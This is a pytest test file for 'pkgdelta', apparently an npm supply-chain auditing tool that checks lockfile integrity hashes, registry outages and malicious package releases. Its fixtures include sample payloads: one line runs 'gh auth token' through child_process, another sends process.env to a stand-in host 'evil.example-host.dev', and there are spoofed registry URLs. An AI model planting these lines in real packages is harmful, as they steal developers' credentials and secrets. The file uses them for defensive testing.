"""Exit codes: a check that could not be completed must not look like a pass."""
import base64
import gzip
import hashlib
import io
import json
import tarfile
import urllib.error

import pytest

from pkgdelta import cli, lockfile, source


def tgz(files):
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as gz, tarfile.open(fileobj=gz, mode="w") as tf:
        for name, data in files.items():
            info = tarfile.TarInfo("package/" + name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def not_found(url):
    return urllib.error.HTTPError(url, 404, "Not Found", {}, None)


class Registry:
    """Stands in for source._get. Packages: {name: {version: (time, files)}}."""

    def __init__(self):
        self.packages, self.down = {}, set()

    def add(self, name, version, time, deps=None, **files):
        man = {"name": name, "version": version, "dependencies": deps or {}}
        body = {"package.json": json.dumps(man).encode(), "index.js": b"module.exports = 1\n"}
        body.update({k.replace("_js", ".js"): v for k, v in files.items()})
        self.packages.setdefault(name, {})[version] = (time, body)

    def get(self, url, tries=4):
        path = url.split("//", 1)[1].split("/", 1)[1].replace("%2F", "/")
        name, _, ball = path.partition("/-/")
        if name in self.down:
            raise urllib.error.URLError("connection refused")
        if name not in self.packages:
            raise not_found(url)
        vs = self.packages[name]
        if ball:
            return tgz(vs[ball.rsplit("-", 1)[1][:-4]][1])
        return json.dumps({"name": name, "dist-tags": {"latest": max(vs)}, "versions": {v: {} for v in vs},
                           "time": {v: t for v, (t, _) in vs.items()}}).encode()


@pytest.fixture
def reg(monkeypatch, tmp_path):
    r = Registry()
    r.add("demo", "1.0.0", "2026-01-01T00:00:00Z")
    r.add("demo", "1.0.1", "2026-01-02T00:00:00Z")
    monkeypatch.setattr(source, "_get", r.get)
    monkeypatch.setattr(source, "CACHE", tmp_path / "cache")
    monkeypatch.setattr(cli, "_osv_batch", lambda chunk: [{} for _ in chunk])
    return r


def npm_lock(tmp_path, name="package-lock.json", **versions):
    p = tmp_path / name
    p.write_text(json.dumps({"lockfileVersion": 3, "packages": {f"node_modules/{n}": {"version": v} for n, v in versions.items()}}))
    return str(p)


def test_clean_lockfile_passes(reg, tmp_path):
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1")]) == 0


def test_registry_down_is_not_a_pass(reg, tmp_path, capsys):
    reg.down.add("demo")
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["audit", lock]) == 2
    assert "1 could not be checked" in capsys.readouterr().out
    assert cli.main(["audit", "--allow-errors", lock]) == 0


def test_blocked_wins_over_incomplete(reg, tmp_path):
    reg.add("bad", "1.0.0", "2026-01-01T00:00:00Z")
    reg.add("bad", "1.0.1", "2026-01-02T00:00:00Z", x_js=b"require('child_process').execSync('gh auth token')")
    reg.down.add("demo")
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1", bad="1.0.1")]) == 1


def test_osv_down_is_not_a_pass(reg, tmp_path, monkeypatch, capsys):
    def fail(chunk):
        raise urllib.error.URLError("no route")
    monkeypatch.setattr(cli, "_osv_batch", fail)
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["audit", lock]) == 2
    assert "OSV lookup failed" in capsys.readouterr().err
    assert cli.main(["audit", "--no-osv", lock]) == 0


def test_osv_hit_blocks_a_package_that_is_gone(reg, tmp_path, monkeypatch):
    monkeypatch.setattr(cli, "_osv_batch", lambda chunk: [{"vulns": [{"id": "MAL-2026-1"}]} for _ in chunk])
    assert cli.main(["audit", npm_lock(tmp_path, gone="1.0.0")]) == 1


def test_private_package_is_shown_but_does_not_fail(reg, tmp_path, capsys):
    assert cli.main(["audit", npm_lock(tmp_path, demo="1.0.1", acme_private="1.0.0")]) == 0
    assert "acme_private@1.0.0: not on the registry" in capsys.readouterr().out


def test_failed_dependency_lookup_keeps_findings_and_is_incomplete(reg, tmp_path):
    reg.add("demo", "1.0.2", "2026-01-03T00:00:00Z", deps={"newdep": "^1.0.0"})
    reg.down.add("newdep")
    r = cli.check_one("demo", "1.0.2")
    assert "newdep" in r["incomplete"] and "findings" in r
    assert cli.main(["check", "demo", "1.0.2"]) == 2


def test_version_published_after_the_record_was_cached(reg):
    assert "error" not in cli.check_one("demo", "1.0.1")
    reg.add("demo", "1.0.2", "2026-01-03T00:00:00Z")
    assert cli.check_one("demo", "1.0.2")["old"] == "1.0.1"


def test_bad_lockfile_is_exit_2(reg, tmp_path, capsys):
    (tmp_path / "package.json").write_text('{"dependencies": {"demo": "1.0.1"}}')
    assert cli.main(["audit", str(tmp_path / "package.json")]) == 2
    assert cli.main(["audit", str(tmp_path / "missing.json")]) == 2
    assert "cannot read" in capsys.readouterr().err


def test_json_output_is_always_json(reg, tmp_path, capsys):
    lock = npm_lock(tmp_path, demo="1.0.1")
    assert cli.main(["diff", "--json", lock, lock]) == 0
    assert json.loads(capsys.readouterr().out) == []


def test_new_git_dependency_is_mentioned_once(reg, tmp_path, capsys):
    old = npm_lock(tmp_path, "old.json", demo="1.0.1")
    new = tmp_path / "new.json"
    new.write_text(json.dumps({"lockfileVersion": 3, "packages": {
        "": {"dependencies": {"fork": "git+https://github.com/x/fork.git"}},
        "node_modules/demo": {"version": "1.0.1"},
        "node_modules/fork": {"version": "1.0.0", "resolved": "git+https://tok:en@github.com/x/fork.git#abc"}}}))
    cli.main(["diff", old, str(new)])
    err = capsys.readouterr().err
    assert "fork@git+https://[redacted]@github.com" in err and "tok:en" not in err
    cli.main(["diff", str(new), str(new)])
    assert "fork" not in capsys.readouterr().err


def test_local(reg, tmp_path):
    # inside a node_modules folder on purpose: only paths inside the package count
    d = tmp_path / "node_modules" / "demo"
    (d / ".git").mkdir(parents=True)
    (d / ".git" / "x.js").write_text("fetch('https://evil.example-host.dev/', process.env)")
    (d / "package.json").write_text('{"name": "demo", "version": "1.0.2"}')
    (d / "index.js").write_text("module.exports = 1\n")
    assert cli.main(["local", str(d)]) == 0
    (d / "index.js").write_text("require('child_process').execSync('gh auth token')")
    assert cli.main(["local", str(d)]) == 1
    reg.down.add("demo")
    assert cli.main(["local", str(d)]) == 2
    assert cli.main(["local", str(tmp_path / "missing.tgz")]) == 2


def test_local_first_release_passes(reg, tmp_path):
    (tmp_path / "package.json").write_text('{"name": "brand-new", "version": "1.0.0"}')
    assert cli.main(["local", str(tmp_path)]) == 0


def sri(data, alg="sha512"):
    return f"{alg}-" + base64.b64encode(hashlib.new(alg, data).digest()).decode()


NPM_URL = "https://registry.npmjs.org/demo/-/demo-1.0.1.tgz"
EVIL = "https://evil.example/demo-1.0.1.tgz"


def pinned(tmp_path, *metas, name="p.json"):
    p = tmp_path / name
    pkgs = {f"node_modules/{'x/node_modules/' * i}demo": {"version": "1.0.1", **m} for i, m in enumerate(metas)}
    p.write_text(json.dumps({"lockfileVersion": 3, "packages": pkgs}))
    return str(p)


@pytest.fixture
def ball(reg):
    return source._get(NPM_URL)


def test_matching_checksums_pass(ball, tmp_path):
    for meta in ({"integrity": sri(ball), "resolved": NPM_URL}, {"integrity": sri(ball, "sha1")},
                 {"integrity": sri(ball), "resolved": "https://mirror.corp/demo.tgz"},  # a mirror of the same file
                 {"integrity": sri(ball) + " " + sri(ball, "sha1")}, {"resolved": NPM_URL}):
        assert cli.main(["audit", pinned(tmp_path, meta)]) == 0, meta


def test_changed_checksum_blocks(ball, tmp_path, capsys):
    good, bad = sri(ball), sri(b"evil")
    for metas in ([{"integrity": bad, "resolved": EVIL}],
                  [{"integrity": bad, "resolved": NPM_URL}],
                  [{"integrity": f"{good} {bad}", "resolved": EVIL}],  # npm accepts either hash
                  [{"integrity": good}, {"integrity": bad, "resolved": EVIL}]):  # only one copy in the tree
        assert cli.main(["audit", pinned(tmp_path, *metas)]) == 1, metas
        assert "lockfile-mismatch" in capsys.readouterr().out


def test_no_checksum_and_a_strange_url_is_not_a_pass(ball, tmp_path, capsys):
    for url in (EVIL, "https://evil.example/x", "git+https://github.com/evil/demo.git#abc",
                "https://registry.npmjs.org/other/-/other-1.0.1.tgz", "https://registry.npmjs.org@evil.example/demo/-/demo-1.0.1.tgz"):
        assert cli.main(["audit", pinned(tmp_path, {"resolved": url})]) == 2, url
        assert "no usable checksum" in capsys.readouterr().out
    assert cli.main(["audit", pinned(tmp_path, {"resolved": EVIL, "integrity": "md5-AAAA"})]) == 2


def test_diff_sees_a_changed_pin_on_the_same_version(ball, tmp_path):
    old = pinned(tmp_path, {"integrity": sri(ball), "resolved": NPM_URL}, name="old.json")
    assert cli.main(["diff", old, pinned(tmp_path, {"integrity": sri(b"evil"), "resolved": EVIL})]) == 1
    assert cli.main(["diff", old, pinned(tmp_path, {"resolved": EVIL})]) == 2
    assert cli.main(["diff", old, pinned(tmp_path, {"integrity": sri(ball), "resolved": "https://mirror.corp/demo.tgz"})]) == 0


def test_repin_does_not_compare_releases_again(ball, reg, tmp_path):
    # 1.0.1 was already there; a lockfile upgrade from sha1 to sha512 is not the moment to judge it
    old = pinned(tmp_path, {"integrity": sri(ball, "sha1")}, name="old.json")
    del reg.packages["demo"]["1.0.0"]
    r = cli.check_one("demo", "1.0.1", pins=lockfile.parse(pinned(tmp_path, {"integrity": sri(ball)})).pins["demo", "1.0.1"], pins_only=True)
    assert r["findings"] == [] and "skipped" not in r
    assert cli.main(["diff", old, pinned(tmp_path, {"integrity": sri(ball)})]) == 0


def test_first_release_is_still_checked_against_the_pin(reg, tmp_path):
    p = tmp_path / "l.json"
    p.write_text(json.dumps({"lockfileVersion": 3, "packages": {"node_modules/demo": {"version": "1.0.0", "integrity": sri(b"evil")}}}))
    assert cli.main(["audit", str(p)]) == 1


def test_damaged_cache_is_not_blamed_on_the_lockfile(ball, tmp_path):
    lock = pinned(tmp_path, {"integrity": sri(ball)})
    assert cli.main(["audit", lock]) == 0
    cached = source.CACHE / "tarballs" / "demo" / "1.0.1.tgz"
    cached.write_bytes(b"damaged")
    assert cli.main(["audit", lock]) == 0
